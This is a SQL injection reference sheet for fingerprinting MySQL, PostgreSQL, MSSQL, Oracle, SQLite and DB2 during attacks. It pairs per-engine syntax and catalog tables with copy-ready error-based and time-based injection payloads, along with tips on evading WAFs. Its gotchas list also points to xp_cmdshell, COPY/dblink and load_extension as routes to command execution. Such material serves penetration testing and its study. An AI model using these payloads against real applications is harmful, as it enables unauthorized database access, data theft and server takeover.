# DBMS-Specific Syntax & Fingerprinting

Fingerprint the DBMS **before** firing complex payloads — the right `SLEEP`, concat,
comment, and catalog differ per engine, and guessing burns requests and trips WAFs.
Legend: `‹…›` placeholder · `⚑` gotcha · `★` high-signal.

---

## Fingerprinting ladder (fastest signal first)

**▸ 1. String-concatenation differential ★.** The concat that returns the *same* string
tells you the family in one request.

| Payload that yields `ab` | DBMS |
|---|---|
| `'a' 'b'` (adjacent) or `CONCAT('a','b')` | MySQL/MariaDB |
| `'a'+'b'` | MSSQL |
| `'a'\|\|'b'` | Oracle, PostgreSQL, SQLite, DB2 |
| `CONCAT('a','b')` (2-arg only in Oracle) | Oracle |

**▸ 2. Version function.** Once family is known, confirm exact engine.

| DBMS | Version expression |
|---|---|
| MySQL/MariaDB | `@@version`, `VERSION()`, `@@version_comment` (MariaDB string differs) |
| PostgreSQL | `version()`, `current_setting('server_version')` |
| MSSQL | `@@version`, `SERVERPROPERTY('productversion')` |
| Oracle | `(SELECT banner FROM v$version WHERE rownum=1)`, `SELECT * FROM v$version` |
| SQLite | `sqlite_version()` |
| DB2 | `(SELECT service_level FROM sysibmadm.env_inst_info)` |

**▸ 3. Comment style.** `#` → MySQL only. `-- -` universal. `/* */` universal inline.
MySQL executes `/*!50000 ... */` (versioned); no one else does.

**▸ 4. Error-signature grep.** Map the leaked error text:
`You have an error in your SQL syntax` → MySQL · `unterminated quoted string` /
`invalid input syntax for` → PostgreSQL · `Unclosed quotation mark` /
`Conversion failed when converting` → MSSQL · `ORA-00933` / `ORA-01756` → Oracle ·
`SQLITE_ERROR` → SQLite · `SQLSTATE` / `SQLCODE` → DB2.

**▸ 5. DBMS-unique probe (no-error confirmation).** Each returns true only on its engine:
```sql
AND @@version=@@version            -- MySQL/MSSQL (both have @@version; disambiguate by concat)
AND 1=(SELECT 1 FROM dual)         -- Oracle/MySQL have dual; PG/MSSQL do not
AND 1=(SELECT 1)                   -- PG/MSSQL/SQLite OK without FROM; Oracle needs FROM dual
AND rownum=rownum                  -- Oracle only
```

---

## Master syntax matrix

| Need | MySQL/MariaDB | PostgreSQL | MSSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| **Version** | `@@version` | `version()` | `@@version` | `banner FROM v$version` | `sqlite_version()` |
| **Current user** | `current_user()`,`user()` | `current_user` | `SYSTEM_USER`,`USER_NAME()` | `USER` (FROM dual) | — |
| **Current DB** | `database()` | `current_database()` | `DB_NAME()` | `SELECT ora_database_name FROM dual` | — |
| **Concat** | `CONCAT(a,b)`, `a b` | `a\|\|b`,`CONCAT(a,b)` | `a+b`,`CONCAT(a,b)` | `a\|\|b`,`CONCAT(a,b)` | `a\|\|b` |
| **Substring** | `SUBSTRING(s,p,l)`,`MID` | `SUBSTRING(s,p,l)`,`substr` | `SUBSTRING(s,p,l)` | `SUBSTR(s,p,l)` | `SUBSTR(s,p,l)` |
| **Char from code** | `CHAR(65)` | `chr(65)` | `CHAR(65)` | `CHR(65)` | `char(65)` |
| **ASCII of char** | `ASCII(c)`,`ORD` | `ASCII(c)` | `ASCII(c)`,`UNICODE` | `ASCII(c)` | `unicode(c)` |
| **Length** | `LENGTH`,`CHAR_LENGTH` | `length`,`char_length` | `LEN` | `LENGTH` | `length` |
| **Comment** | `-- -`,`#`,`/* */` | `--`,`/* */` | `--`,`/* */` | `--`,`/* */` | `--`,`/* */` |
| **Line/limit N rows** | `LIMIT n` | `LIMIT n` | `TOP n` / `OFFSET..FETCH` | `WHERE rownum<=n` / `FETCH FIRST` | `LIMIT n` |
| **Sleep/delay** | `SLEEP(n)`,`BENCHMARK` | `pg_sleep(n)` | `WAITFOR DELAY '0:0:n'` | `DBMS_PIPE.RECEIVE_MESSAGE('a',n)` | *(none — use heavy query)* |
| **Dummy table** | `dual` (optional) | *(omit FROM)* | *(omit FROM)* | `dual` (required) | *(omit FROM)* |
| **String → number cast** | implicit | `CAST(x AS int)` | `CONVERT(int,x)`,`CAST` | `TO_NUMBER`,`CAST` | `CAST(x AS int)` |
| **Hex literal** | `0x61` | `'\x61'`/`decode` | `0x61` | `UTL_RAW`/`CHR` | `x'61'` |
| **Stacked queries** | driver-dependent | yes (`;`) | yes (`;`) | no (single stmt via most drivers) | yes (`executescript`) |

---

## Catalog / schema enumeration per DBMS

| DBMS | List DBs/schemas | List tables | List columns |
|---|---|---|---|
| **MySQL** | `schema_name FROM information_schema.schemata` | `table_name FROM information_schema.tables WHERE table_schema=database()` | `column_name FROM information_schema.columns WHERE table_name='‹t›'` |
| **PostgreSQL** | `datname FROM pg_database` | `table_name FROM information_schema.tables` / `relname FROM pg_class WHERE relkind='r'` | `column_name FROM information_schema.columns WHERE table_name='‹t›'` |
| **MSSQL** | `name FROM master..sysdatabases` | `name FROM ‹db›..sysobjects WHERE xtype='U'` / `information_schema.tables` | `name FROM syscolumns WHERE id=object_id('‹t›')` |
| **Oracle** | `owner FROM all_tables` (schemas) | `table_name FROM all_tables` (or `user_tables`) | `column_name FROM all_tab_columns WHERE table_name='‹T›'` (UPPER-case!) |
| **SQLite** | *(single file)* | `name FROM sqlite_master WHERE type='table'` | `sql FROM sqlite_master WHERE name='‹t›'` / `PRAGMA table_info(‹t›)` |
| **DB2** | `schemaname FROM syscat.schemata` | `tabname FROM syscat.tables` | `colname FROM syscat.columns WHERE tabname='‹T›'` |

⚑ **Oracle** stores unquoted identifiers upper-case → match `table_name='USERS'`.
⚑ **Oracle** every `SELECT` needs a `FROM` → use `FROM dual`.
⚑ **MSSQL** cross-DB: prefix `‹db›..sysobjects`; use `OBJECT_ID`/`object_id()`.

---

## Per-DBMS error-based one-liners (copy-ready)

```sql
-- MySQL
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -
' AND updatexml(1,concat(0x7e,(SELECT user())),1)-- -

-- PostgreSQL
' AND 1=CAST((SELECT version()) AS int)-- -
' AND 1=CAST((SELECT string_agg(usename,',') FROM pg_user) AS int)-- -

-- MSSQL
' AND 1=CONVERT(int,(SELECT @@version))-- -
' AND 1=CAST((SELECT TOP 1 name FROM sysobjects WHERE xtype='U') AS int)-- -

-- Oracle
' AND 1=(SELECT UPPER(XMLType(chr(60)||(SELECT user FROM dual)||chr(62))) FROM dual)-- -
' AND 1=ctxsys.drithsx.sn(1,(SELECT user FROM dual))-- -
```

## Per-DBMS time-based one-liners

```sql
-- MySQL         ' AND IF(1=1,SLEEP(5),0)-- -                          / BENCHMARK(5000000,SHA1(1))
-- PostgreSQL    '||(SELECT CASE WHEN(1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)--
-- MSSQL         '; IF(1=1) WAITFOR DELAY '0:0:5'--
-- Oracle        ' AND 1=(CASE WHEN(1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1 END)-- -
-- SQLite        ' AND 1=(SELECT ... FROM (heavy cartesian join) )-- -   (no sleep function)
```

---

## DBMS-specific gotchas worth memorizing

- **MySQL** `--` must be followed by whitespace/control → always use `-- -`. `#` works.
  `secure_file_priv` governs `LOAD_FILE`/`INTO OUTFILE`. `@@version` ends with `-MariaDB`
  on MariaDB. `information_schema` requires `table_schema=database()` to scope.
- **PostgreSQL** strong typing → cast errors are reliable; `||` concat; stacked queries
  common; `COPY`/`dblink`/large objects power file/RCE (`07`). `string_agg` for multi-row.
- **MSSQL** stacked queries + `xp_cmdshell`/`xp_dirtree`/`OPENROWSET` make it the richest
  RCE/OOB target. `TOP n` not `LIMIT`. `+` concat. `CONVERT/CAST` error channel.
- **Oracle** verbose and strict: `FROM dual`, upper-case identifiers, no `LIMIT` (use
  `rownum`/`FETCH FIRST`), no stacked queries via most drivers, rich OOB via `UTL_*`/XXE.
- **SQLite** no sleep func, no users/privs model; file-backed; `sqlite_master` catalog;
  `load_extension`/`ATTACH DATABASE`/`randomblob` tricks; `executescript` enables stacking.
- **DB2** uses `SYSCAT.*`/`SYSIBM.SYSTABLES` catalogs, `||` concat, `FETCH FIRST n ROWS
  ONLY`; delay via a heavy query; identifiers upper-case.
